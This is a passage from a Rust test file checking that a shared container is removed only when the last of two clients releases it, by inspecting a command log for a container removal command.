                .with_options(ContainerOptions { run_as: RunAs::Root, ..Default::default() })
        };
        let (a, b) = (client(), client());
        a.start_or_resume(false, &|_| {}).unwrap();
        b.start_or_resume(false, &|_| {}).unwrap();
        std::fs::write(&log, "").unwrap();
        assert!(!a.remove_if_unused().unwrap(), "B is still using it");
        assert!(!std::fs::read_to_string(&log).unwrap().contains("rm -f"));
        // The last one out removes it (retried: a released lock can look held
        // for a moment while this process forks for other tests).
        let removed = (0..200).any(|_| b.remove_if_unused().unwrap() || {
            std::thread::sleep(Duration::from_millis(10));
            false
        });
        assert!(removed);
        assert!(std::fs::read_to_string(&log).unwrap().contains("rm -f demo-"));
    }
}
